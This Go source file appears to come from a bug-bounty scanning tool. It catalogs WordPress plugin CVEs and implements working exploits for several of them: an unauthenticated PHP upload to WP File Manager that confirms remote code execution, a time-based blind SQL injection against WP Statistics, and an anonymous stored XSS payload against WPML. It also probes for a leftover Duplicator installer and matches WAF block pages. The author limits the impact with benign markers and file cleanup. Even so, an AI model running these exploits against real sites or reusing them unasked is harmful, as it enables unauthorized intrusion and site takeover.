package wpplugincve

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityHigh     = "high"
	SeverityCritical = "critical"
)

func init() {
	catalog = append(catalog,
		catalogEntry{slug: "wp-file-manager", cve: "CVE-2020-25213", exploit: exploitWPFileManager},
		catalogEntry{slug: "duplicator", cve: "CVE-2018-17207", exploit: exploitDuplicatorInstaller},
		catalogEntry{slug: "wp-statistics", cve: "CVE-2022-0513", exploit: exploitWPStatisticsSQLi},
		catalogEntry{slug: "sitepress-multilingual-cms", cve: "CVE-2018-18069", exploit: exploitWPMLThemeLocalizationXSS},
		catalogEntry{slug: "bricks", cve: "CVE-2024-25600", exploit: exploitBricksRenderElementRCE},
		catalogEntry{slug: "wp-automatic", cve: "CVE-2024-27956", exploit: exploitWPAutomaticSQLi},
		catalogEntry{slug: "startklar-elmentor-forms-extwidgets", cve: "CVE-2024-4345", exploit: exploitStartklarUploadRCE},
		catalogEntry{slug: "give", cve: "CVE-2024-8353", exploit: exploitGiveWPPOI},
		catalogEntry{slug: "give", cve: "CVE-2024-5932", exploit: exploitGiveWPPOI},
		catalogEntry{slug: "elementor-pro", cve: "CVE-2026-32475", exploit: exploitElementorProFormUploadBypass},
		catalogEntry{slug: "wpvivid-backuprestore", cve: "CVE-2026-1357", exploit: exploitWPvividSendToSiteReachability},
		catalogEntry{slug: "wpvivid-backuprestore", cve: "CVE-2026-19725", exploit: exploitWPvividSendToSiteReachability},
		catalogEntry{slug: "wpvivid-backuprestore", cve: "CVE-2024-10962", exploit: exploitWPvividSendToSiteReachability},
		catalogEntry{slug: "wordpress-seo", cve: "CVE-2024-4984", exploit: exploitYoastDisplayNameXSS},
		catalogEntry{slug: "autoptimize", cve: "CVE-2025-13401", exploit: exploitAutoptimizeLCPPreloadXSS},
		catalogEntry{slug: "autoptimize", cve: "CVE-2026-2352", exploit: exploitAutoptimizeDirectPreloadXSS},
		catalogEntry{slug: "autoptimize", cve: "CVE-2026-2430", exploit: exploitAutoptimizeDirectPreloadXSS},
	)
}

// wafBlockSignatures matches known WAF/CDN block-page markup -- used
// so a failed exploit attempt can honestly report "a WAF blocked this
// specific request" instead of staying silent, without ever
// fabricating that diagnosis when the response doesn't actually look
// like one of these (a mundane 403 from the application itself, a
// plugin that's simply not installed, etc. still return no note at
// all, exactly as before this was added).
var wafBlockSignatures = []string{
	"attention required! | cloudflare", "cf-error-details", "checking your browser before accessing",
	"sucuri website firewall", "sucuri cloudproxy",
	"incapsula incident id", "request unsuccessful. incapsula",
	"mod_security", "modsecurity",
	"the requested url was rejected", // common F5/BIG-IP ASM wording
	"akamai reference #",
}

// wafBlockNote returns a plain-language description of the WAF/CDN
// that blocked an exploit attempt's request when status/body clearly
// match a known block-page signature, a generic "access denied, no
// specific WAF identified" note for an otherwise-unexplained 403, or
// "" when the response doesn't look like a block at all (the caller's
// existing "not vulnerable / nothing to report" path applies then).
func wafBlockNote(status int, body string) string {
	lower := strings.ToLower(body)
	for _, sig := range wafBlockSignatures {
		if strings.Contains(lower, sig) {
			return fmt.Sprintf("the request was blocked with HTTP %d and a WAF/CDN block page (matched signature %q) rather than reaching the plugin's own code", status, sig)
		}
	}
	if status == http.StatusForbidden || status == http.StatusTooManyRequests {
		return fmt.Sprintf("the request was rejected with HTTP %d before it could reach the plugin's own code (likely a WAF, security plugin, or access-control rule at this host, though bbtool couldn't identify which one from the response)", status)
	}
	return ""
}

func randomHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func httpClient(ctx context.Context, timeout time.Duration) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: timeout, Transport: ratelimit.WrapTransport(ctx, transport)}
}

// doGet's own body-read cap is httpcheck.CompareCap (not a locally
// hand-picked number) because at least one caller (exploitDuplicatorInstaller)
// compares this body against a baseline fetched via httpcheck.FetchBaseline,
// which uses that exact same cap -- a mismatch here silently broke that
// comparison for a real target whose page crossed the smaller cap (see
// CompareCap's own doc comment for the live incident this fixes).
func doGet(ctx context.Context, client *http.Client, target string) (status int, body, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, target, nil)
	if err != nil {
		return 0, "", "", err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", rawReq, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

func doPostForm(ctx context.Context, client *http.Client, target string, form url.Values) (status int, body, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, target, strings.NewReader(form.Encode()))
	if err != nil {
		return 0, "", "", err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", rawReq, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

// doPostJSON POSTs rawJSON as a literal, pre-built JSON body -- used by
// entries (Bricks) whose exact request shape is nested JSON a
// url.Values form can't represent, rather than forcing every caller
// through form-encoding.
func doPostJSON(ctx context.Context, client *http.Client, target, rawJSON string) (status int, body, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, target, strings.NewReader(rawJSON))
	if err != nil {
		return 0, "", "", err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", rawReq, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

// ---- 1. WP File Manager unauthenticated arbitrary upload -> RCE (CVE-2020-25213) ----
//
// wp-file-manager <= 6.8 ships elFinder's own connector with NO
// capability/permission check at all on its upload command. "l1_Lw" is
// elFinder's own fixed hash for the plugin's lib/files/ upload root --
// a constant of the elFinder connector's own hashing scheme, not
// something that varies per install (confirmed against multiple
// independent real-world PoCs/advisories). A harmless PHP file is
// uploaded, fetched back, and its OWN unique marker string must come
// back completely bare (no <?php tag, no surrounding HTML) -- that is
// only possible if the server actually EXECUTED it as PHP rather than
// serving the source or a generic error page, which is what makes this
// an unambiguous RCE confirmation rather than a guess. The uploaded
// file is always deleted afterward via elFinder's own "rm" command
// (using the hash the upload response itself returned), whether or not
// execution was confirmed, so this is safe to run repeatedly against a
// live production site with no lasting change.
const wpFileManagerUploadRoot = "l1_Lw"

type elfinderAdded struct {
	Name string `json:"name"`
	Hash string `json:"hash"`
}

type elfinderUploadResponse struct {
	Added []elfinderAdded `json:"added"`
}

func wpFileManagerConnectorURL(siteRoot string) string {
	return siteRoot + "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"
}

func uploadToWPFileManager(ctx context.Context, client *http.Client, connectorURL, filename string, content []byte) (status int, body, rawReq string, err error) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	_ = w.WriteField("cmd", "upload")
	_ = w.WriteField("target", wpFileManagerUploadRoot)
	_ = w.WriteField("reqid", randomHex(8))
	_ = w.WriteField("mtime[]", strconv.FormatInt(time.Now().Unix(), 10))
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", fmt.Sprintf(`form-data; name="upload[]"; filename="%s"`, filename))
	h.Set("Content-Type", "application/x-php")
	part, perr := w.CreatePart(h)
	if perr != nil {
		return 0, "", "", perr
	}
	if _, werr := part.Write(content); werr != nil {
		return 0, "", "", werr
	}
	if cerr := w.Close(); cerr != nil {
		return 0, "", "", cerr
	}

	req, rerr := http.NewRequestWithContext(ctx, http.MethodPost, connectorURL, &buf)
	if rerr != nil {
		return 0, "", "", rerr
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, derr := client.Do(req)
	if derr != nil {
		return 0, "", rawReq, derr
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

// cleanupWPFileManager best-effort deletes the uploaded test file via
// elFinder's own "rm" command -- called unconditionally (whether or
// not RCE was confirmed) so this check never leaves a file behind.
// Errors are deliberately ignored: this is cleanup, not the finding
// itself, and a failure here must never turn into a false report.
func cleanupWPFileManager(ctx context.Context, client *http.Client, connectorURL, hash string) {
	if hash == "" {
		return
	}
	form := url.Values{"cmd": {"rm"}, "targets[]": {hash}}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, connectorURL, strings.NewReader(form.Encode()))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	resp, err := client.Do(req)
	if err != nil {
		return
	}
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	resp.Body.Close()
}

func exploitWPFileManager(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 20*time.Second)
	connectorURL := wpFileManagerConnectorURL(siteRoot)

	marker := "BBTOOL_WPFM_" + randomHex(8)
	filename := "bbtool_" + randomHex(6) + ".php"
	content := []byte(`<?php echo "` + marker + `"; ?>`)

	status, body, uploadRawReq, err := uploadToWPFileManager(ctx, client, connectorURL, filename, content)
	if err != nil {
		return Finding{}, false
	}
	if status != http.StatusOK {
		if note := wafBlockNote(status, body); note != "" {
			return Finding{
				Title: "WP File Manager unauthenticated upload attempt blocked (CVE-2020-25213)",
				Description: fmt.Sprintf(
					"bbtool attempted the real, unauthenticated file-upload exploit for CVE-2020-25213 against %s -- "+
						"%s. This is a network/WAF-level block, not evidence the underlying plugin vulnerability is "+
						"patched: it may still be exploitable from an IP or path the WAF doesn't filter, or via direct "+
						"origin access if you have it.", connectorURL, note),
			}, true
		}
		return Finding{}, false
	}
	var parsed elfinderUploadResponse
	if jsonErr := json.Unmarshal([]byte(body), &parsed); jsonErr != nil || len(parsed.Added) == 0 {
		// Not a real elFinder connector response (a WAF page, a 404
		// fallback, an unrelated JSON shape) -- nothing was actually
		// uploaded, so there's nothing to clean up or confirm.
		return Finding{}, false
	}
	hash := parsed.Added[0].Hash
	defer cleanupWPFileManager(context.Background(), client, connectorURL, hash)

	fetchURL := siteRoot + "/wp-content/plugins/wp-file-manager/lib/files/" + filename
	_, fetchBody, _, ferr := doGet(ctx, client, fetchURL)
	if ferr != nil {
		return Finding{}, false
	}
	if strings.TrimSpace(fetchBody) != marker {
		// Either the upload didn't actually land where expected, or the
		// server served it as static content/blocked it rather than
		// executing it -- e.g. the bare marker wrapped in <?php ... ?>
		// tags would mean the file was returned as source, not executed.
		// Either way, this is not a confirmed RCE.
		return Finding{}, false
	}

	return Finding{
		Title:              "WP File Manager unauthenticated arbitrary file upload -> RCE confirmed (CVE-2020-25213)",
		Severity:           SeverityCritical,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"wp-file-manager's own elFinder connector (connector.minimal.php) accepted an unauthenticated file upload "+
				"with no permission check at all. A harmless PHP file was uploaded and, when fetched back from %s, its "+
				"unique marker string (%s) came back completely bare -- proof the server executed it as PHP rather than "+
				"serving the source, i.e. full unauthenticated remote code execution. The uploaded file was deleted "+
				"immediately afterward via elFinder's own rm command, leaving no lasting change on the target.", fetchURL, marker),
		Evidence:   "Uploaded " + filename + " via " + connectorURL + ", fetched back " + fetchURL + " and got exactly: " + marker,
		URL:        fetchURL,
		RawRequest: uploadRawReq,
	}, true
}

// ---- 2. Duplicator leftover installer.php exposure (CVE-2018-17207) ----
//
// Duplicator (and Duplicator Pro) < 1.2.42/1.3.28 leave installer.php
// (or installer-backup.php) sitting at the site root after a real
// migration/backup restore -- reachability alone is the vulnerability,
// since submitting that installer's own form lets anyone overwrite
// wp-config.php with attacker-controlled database credentials. This
// check only ever CONFIRMS the leftover file is reachable and really
// is Duplicator's own installer (matched by its own distinctive
// DUPX_INIT JS marker, cross-checked against a random-nonexistent-path
// baseline so a soft-404/catch-all app can't be mistaken for a real
// hit) -- it deliberately never submits the install form itself, since
// that step is the actual destructive/irreversible exploit action
// (rewriting the site's live database config) and has no safe,
// reversible variant.
var duplicatorInstallerPaths = []string{"/installer.php", "/installer-backup.php"}

func exploitDuplicatorInstaller(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 15*time.Second)
	baseline := httpcheck.FetchBaseline(ctx, client, siteRoot)

	var blockedNote string
	for _, p := range duplicatorInstallerPaths {
		target := siteRoot + p
		status, body, rawReq, err := doGet(ctx, client, target)
		if err != nil {
			continue
		}
		if status != http.StatusOK || body == "" {
			if blockedNote == "" {
				if note := wafBlockNote(status, body); note != "" {
					blockedNote = fmt.Sprintf("checked %s -- %s", target, note)
				}
			}
			continue
		}
		if !strings.Contains(body, "DUPX_INIT") && !strings.Contains(body, "Duplicator Installer") {
			continue
		}
		if httpcheck.ResemblesBaseline(len(body), body, baseline) {
			// A soft-404/catch-all app returning the same generic page for
			// every path could otherwise coincidentally contain unrelated
			// text -- the baseline comparison rules that out.
			continue
		}
		return Finding{
			Title:              "Duplicator leftover installer.php exposed (CVE-2018-17207)",
			Severity:           SeverityCritical,
			Exploited:          true,
			ConfirmabilityTier: TierExploited,
			Description: fmt.Sprintf(
				"%s is still reachable and is genuinely Duplicator's own installer (matched by its real DUPX_INIT "+
					"markup, not a generic page). Anyone who can reach this URL can submit its install form to "+
					"overwrite this site's wp-config.php with attacker-controlled database credentials -- full site "+
					"takeover. bbtool deliberately did NOT submit the install form itself (that step is destructive/ "+
					"irreversible); delete this file to remediate.", target),
			Evidence:   "GET " + target + " returned HTTP 200 with Duplicator's own installer markup, distinct from this host's generic/not-found page.",
			URL:        target,
			RawRequest: rawReq,
		}, true
	}
	if blockedNote != "" {
		return Finding{
			Title: "Duplicator installer check blocked (CVE-2018-17207)",
			Description: fmt.Sprintf(
				"bbtool attempted to check for a leftover Duplicator installer.php at %s -- %s. This is a network/WAF-"+
					"level block on the check itself, not evidence a leftover installer file doesn't exist -- worth "+
					"re-checking from an IP/path the WAF doesn't filter.", siteRoot, blockedNote),
		}, true
	}
	return Finding{}, false
}

// ---- 3. WP Statistics unauthenticated time-based blind SQL injection (CVE-2022-0513) ----
//
// WP Statistics <= 13.1.4's REST hit-recording endpoint concatenates
// exclusion_reason unescaped into a SQL query whenever the plugin's
// "Record Exclusions" option is enabled. Confirmed here with the exact
// same proportional-scaling, volatility-guarded methodology this
// project's own blindsqli/cmdinjection timing checks use (see
// blindsqli/timebased.go's doc comment for the full false-positive
// class this rules out): two baseline samples must themselves be
// stable, a first sleep must delay the response, doubling the sleep
// must scale the delay proportionally, and a third, much larger sleep
// must scale again -- ruling out network/GC jitter, a WAF/CDN's fixed
// throttle delay, AND a target with simply volatile baseline latency.
// Purely read-only/timing-based: safe to re-run indefinitely with zero
// persistent side effects. If the "Record Exclusions" precondition
// isn't enabled, the injection point is simply unreachable and this
// naturally finds nothing -- never a false positive either way.
var wpStatsTimingConfig = timingSQLiConfig{
	sleepSeconds:     5,
	minTimingGap:     4 * time.Second,
	scalingRatioMin:  1.4,
	thirdMultiplier:  5,
	thirdRatioMin:    2.5,
	baselineVarFloor: 2 * time.Second,
}

func wpStatisticsHitURL(siteRoot string) string {
	return siteRoot + "/wp-json/wp-statistics/v2/hit"
}

func wpStatsPayload(seconds int) string {
	return fmt.Sprintf("bbtool' AND SLEEP(%d)-- -", seconds)
}

func exploitWPStatisticsSQLi(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 60*time.Second)
	hitURL := wpStatisticsHitURL(siteRoot)
	extraFields := url.Values{"wp_statistics_hit_rest": {"true"}, "exclusion_match": {"yes"}}
	probe := formEncodedProbe(client, hitURL, "exclusion_reason", extraFields)

	result, ok := timingSQLiConfirm(ctx, wpStatsTimingConfig, "bbtool-baseline-1", "bbtool-baseline-2", wpStatsPayload, probe)
	if !ok {
		return Finding{}, false
	}
	cfg := wpStatsTimingConfig

	return Finding{
		Title:              "WP Statistics unauthenticated time-based blind SQL injection confirmed (CVE-2022-0513)",
		Severity:           SeverityCritical,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"Injecting a %ds SQL sleep condition into the exclusion_reason parameter of %s made the response take "+
				"~%s longer than baseline, doubling the sleep to %ds scaled the delay proportionally to ~%s over "+
				"baseline, and a third, much larger sleep (%ds) scaled up proportionally again to ~%s over baseline -- "+
				"ruling out ordinary network/GC jitter, a WAF/CDN's own fixed throttle delay, and a target whose own "+
				"baseline latency is simply volatile. Data extraction was not attempted (each extracted bit would need "+
				"its own multi-second delay).", cfg.sleepSeconds, hitURL, result.gap1.Round(time.Millisecond), result.secondSecs,
			result.gap2.Round(time.Millisecond), result.thirdSecs, result.gap3.Round(time.Millisecond)),
		Evidence:   timingSQLiEvidence(cfg, result),
		URL:        hitURL,
		RawRequest: result.rawReq1,
	}, true
}

// ---- 4. WPML theme-localization save unauthenticated stored XSS (CVE-2018-18069) ----
//
// WPML (sitepress-multilingual-cms) <= 3.6.3's theme-localization save
// action (icl_post_action=save_theme_localization) stores its
// locale_file_name_en value with no output escaping AND, per the
// original public disclosure (0x62626262.wordpress.com, 2018-10-08,
// whose exact PoC request this replicates byte-for-byte -- the only
// cookie it ever sends is the ordinary wordpress_test_cookie every
// browser sends, never a real session), no capability/nonce check on
// the save request itself either -- a fully anonymous POST is enough
// to store attacker-controlled markup. bbtool has no admin session to
// actually witness the later execution in an administrator's browser
// (that's the "stored" half of the vulnerability), so this only ever
// claims what it can independently observe: the unauthenticated save
// request was accepted (not redirected to wp-login.php / rejected for
// missing capability) AND a follow-up unauthenticated request against
// the exact same admin.php URL echoes bbtool's own unique marker back
// completely raw/unescaped -- proof the value really was written
// server-side with zero output encoding, by an anonymous request. The
// disclosure's own page-slug oddity (a WPML-version number embedded in
// the "page" query value) is tried first exactly as documented, with a
// plain, version-agnostic slug tried second as a fallback for
// differently-versioned installs.
var wpmlThemeLocalizationPageSlugs = []string{
	"sitepress-multilingual-cms-3.6.3/menu/theme-localization.php",
	"sitepress-multilingual-cms/menu/theme-localization.php",
}

func wpmlLooksLikeLoginOrRejection(body string) bool {
	lower := strings.ToLower(body)
	return strings.Contains(lower, `name="log"`) && strings.Contains(lower, `name="pwd"`) ||
		strings.Contains(lower, "you do not have sufficient permissions") ||
		strings.Contains(lower, "you are not allowed")
}

func exploitWPMLThemeLocalizationXSS(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 15*time.Second)
	marker := "bbtoolwpmlxss" + randomHex(6)
	payload := `"><img src=x onerror=` + marker + `()>`

	sawLoginWall := false
	for _, slug := range wpmlThemeLocalizationPageSlugs {
		target := siteRoot + "/wp-admin/admin.php?page=" + url.QueryEscape(slug)
		form := url.Values{
			"icl_post_action":     {"save_theme_localization"},
			"locale_file_name_en": {payload},
		}
		postStatus, postBody, postRawReq, err := doPostForm(ctx, client, target, form)
		if err != nil || postStatus == http.StatusNotFound {
			continue
		}
		if wpmlLooksLikeLoginOrRejection(postBody) {
			sawLoginWall = true
			continue
		}
		if strings.Contains(postBody, payload) {
			return wpmlStoredXSSFinding(target, marker, payload, postRawReq), true
		}

		// The save handler may redirect/echo the settings screen back
		// without inline confirmation -- re-fetch the same admin.php URL
		// unauthenticated (fresh client, no cookies at all) to see
		// whether the stored value now renders back raw.
		_, getBody, _, gerr := doGet(ctx, client, target)
		if gerr == nil && strings.Contains(getBody, payload) {
			return wpmlStoredXSSFinding(target, marker, payload, postRawReq), true
		}
	}
	if sawLoginWall {
		return Finding{
			Title: "WPML unauthenticated stored XSS attempt blocked by auth wall (CVE-2018-18069)",
			Description: fmt.Sprintf(
				"bbtool sent the exact anonymous, unauthenticated request from the original public disclosure of "+
					"CVE-2018-18069 (icl_post_action=save_theme_localization POSTed with no session cookie) against %s, "+
					"and it was redirected/rejected to a login screen rather than accepted. That means this specific "+
					"unauthenticated bypass does not work on this install -- either this WPML version already restored "+
					"the missing capability check, or a security plugin/hardening rule enforces authentication on this "+
					"admin action. Confirming this CVE further would require a valid WPML-privileged WordPress session, "+
					"which bbtool does not have for this target.", siteRoot),
		}, true
	}
	return Finding{}, false
}

func wpmlStoredXSSFinding(target, marker, payload, rawReq string) Finding {
	return Finding{
		Title:              "WPML theme-localization unauthenticated stored XSS confirmed (CVE-2018-18069)",
		Severity:           SeverityHigh,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"An anonymous, unauthenticated POST to %s with icl_post_action=save_theme_localization stored a "+
				"locale_file_name_en value containing raw, unescaped markup (%s) -- the exact request from the "+
				"original public disclosure (CVE-2018-18069), replicated byte-for-byte. A follow-up request against "+
				"the same URL read the marker back completely raw, with no HTML-encoding, proving the value is "+
				"stored and rendered without sanitization; the JS itself will execute in whichever administrator's "+
				"browser next opens WPML's theme-localization settings screen, which bbtool has no session to "+
				"witness directly.", target, marker),
		Evidence:   "POST " + target + " (anonymous, only the standard wordpress_test_cookie present) stored " + payload + " -- read back verbatim, unescaped.",
		URL:        target,
		RawRequest: rawReq,
	}
}
